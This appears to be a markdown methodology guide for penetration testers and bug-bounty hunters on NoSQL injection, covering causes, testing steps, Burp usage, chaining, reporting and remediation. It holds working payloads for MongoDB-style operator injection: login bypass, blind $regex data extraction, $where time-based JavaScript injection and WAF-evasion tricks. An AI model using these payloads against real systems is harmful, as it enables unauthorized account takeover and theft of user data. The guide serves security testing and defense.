# NoSQL Injection

## Overview
NoSQL injection abuses applications that build NoSQL queries (MongoDB, CouchDB, Redis, Elasticsearch, etc.) from unsanitized user input. Because NoSQL queries are often **objects**, not strings, attackers inject **operators** (`$ne`, `$gt`, `$regex`, `$where`) to bypass authentication, extract data, or run server-side JavaScript.

---

## Why It Happens
- User input placed directly into a query object: `db.users.find({user: req.body.user, pass: req.body.pass})`
- Body parsers that let a client send an **object** where a string is expected (`user[$ne]=`), so `req.body.user` becomes `{"$ne": null}`
- `$where` / `mapReduce` / `$function` that evaluate server-side JavaScript on attacker input
- String-concatenated queries in query-by-example or search features
- Weak/undocumented type handling (JSON vs form-encoded)

---

## Testing Mindset
- The signature move is turning a string parameter into an **operator object**.
- Boolean differences (login succeeds / list grows) are your oracle; blind extraction uses `$regex` char-by-char.
- JSON bodies make operator injection trivial; form-encoding (`param[$ne]=1`) is the sneaky equivalent.
- `$where`/`$function` can mean RCE-adjacent JS execution and time-based blind.

---

## Where To Test
- Login / authentication endpoints (username + password)
- Search, filter, and query-by-example parameters
- Any JSON API that forwards fields into a query
- Sorting / pagination params (`$orderby`, projection)
- Fields that accept arrays or objects
- GraphQL resolvers backed by Mongo

---

## Testing Methodology

### Step 1 — Authentication Bypass (operator injection)
JSON body:
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": ""}}
```
Form-encoded equivalent:
```
username[$ne]=x&password[$ne]=x
```

### Step 2 — Detection Probes
- Inject operators and watch for behaviour change / errors:
```
'   "   {   }   ;   $where   [$ne]   [$gt]
```
- A `500` or a different result set on `{"$ne":null}` vs a literal value signals injectability.

### Step 3 — Boolean-Based Blind
- Use `$regex` to confirm a condition is evaluated:
```json
{"username":"admin","password":{"$regex":"^a"}}
```
If login/response differs when the regex matches, you have a boolean oracle.

### Step 4 — Blind Data Extraction
- Walk a secret character-by-character:
```json
{"username":"admin","password":{"$regex":"^s"}}   // true?
{"username":"admin","password":{"$regex":"^se"}}  // true?
```
- Automate the prefix search to dump the field.

### Step 5 — `$where` / JavaScript Injection
- If `$where` accepts input, test JS evaluation and time-based blind:
```json
{"$where":"sleep(5000)"}
{"$where":"this.password.length > 8"}
```

### Step 6 — Operator Injection in Other Sinks
- Projection/sort abuse to leak hidden fields, `$regex` ReDoS for DoS, Redis command injection via unsanitized keys.

---

## Filter / WAF / Validation Bypass

When operators are blocked or input is partially sanitized, change how the operator reaches the query engine.

- **Encoding the key**: `user[$ne]` vs `user%5B%24ne%5D` vs JSON `{"$ne":...}` — filters often cover only one representation.
- **Nested / dotted operators**: `user[$not][$eq]`, `{"$or":[{...}]}`, `field.$ne` where dotted notation is honored.
- **Content-type swap**: switch form↔JSON so the body parser produces an object the validator didn't expect.
- **Type juggling**: send arrays (`user[]=admin&user[]=admin`) or numbers where strings are expected to dodge string-only checks.
- **`$regex` option smuggling**: `{"$regex":"admin","$options":"i"}` to bypass case-sensitive blocklists; use `.*` anchors to evade naive pattern filters.
- **Comment / whitespace in `$where`**: JS comments and unicode whitespace to evade keyword blocklists (`$where`, `this['pass'+'word']`).
- **Unicode / fullwidth `$`**: lookalikes the WAF misses but the parser normalizes.

---

## Practical Test Cases
- Login bypass: `{"username":{"$ne":null},"password":{"$ne":null}}`
- Form bypass: `username[$ne]=1&password[$ne]=1`
- Enumerate admin: `{"username":{"$regex":"^adm"}}`
- Blind extraction: iterate `password[$regex]=^<char>`
- JS eval: `{"$where":"sleep(3000)"}` (time-based)
- Projection leak: request extra fields via injected operators

---

## Burp Suite Testing
- **Repeater**: flip string params to `{"$ne":null}` / `param[$ne]=` and compare responses.
- **Intruder**: `$regex` prefix fuzzing for blind extraction.
- **Content-Type switching**: resend the same request as JSON and as form to find the unguarded parser.
- Compare response length/time as the boolean/time oracle.

---

## Automation Ideas
- `nosqlmap` — automated MongoDB injection and extraction.
- `nuclei` templates for common NoSQLi patterns.
- Custom scripts for `$regex` blind extraction.
- `gf`-style pattern matching to flag JSON params feeding queries.

---

## Common Developer Mistakes
- Trusting `req.body.field` to be a string (no type check) before using it in a query
- Allowing operators by not casting to string (`String(req.body.x)`)
- Enabling `$where`/server-side JS on user input
- Building queries by string concatenation for search features

---

## Real Bug Bounty Scenarios
- **Auth bypass**: `{"$ne":null}` on both login fields logs in as the first user (often admin).
- **Account takeover via reset**: `$gt`/`$regex` on a reset-token lookup matches any token.
- **Mass data extraction**: blind `$regex` dumps password hashes or API keys field by field.
- **DoS**: `$where` with a heavy loop, or a catastrophic `$regex`.

---

## Chaining Opportunities
- **NoSQLi + ATO**: auth bypass or token match → full account takeover.
- **NoSQLi + IDOR**: operator injection returns other users' records.
- **$where + RCE-adjacent**: server-side JS for deeper compromise/DoS.
- **NoSQLi + info disclosure**: projection/sort abuse leaks hidden fields.

---

## Reporting Notes
- **Impact**: demonstrate the concrete outcome — logged in as admin, extracted a secret, or returned other users' data.
- **Evidence**: request/response pair showing the operator object and the privileged result; for blind, the char-by-char oracle.
- **Severity**: P1 for auth bypass / mass extraction; P2 for scoped data leak; note DoS separately (often out of scope).
- **Remediation**: cast inputs to the expected type, reject objects where strings are expected, disable `$where`, use an ODM with strict schemas.

---

## References
- [PortSwigger — NoSQL injection](https://portswigger.net/web-security/nosql-injection)
- [OWASP — Testing for NoSQL Injection](https://owasp.org/www-project-web-security-testing-guide/)
- [PayloadsAllTheThings — NoSQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection)
- [nosqlmap](https://github.com/codingo/NoSQLMap)
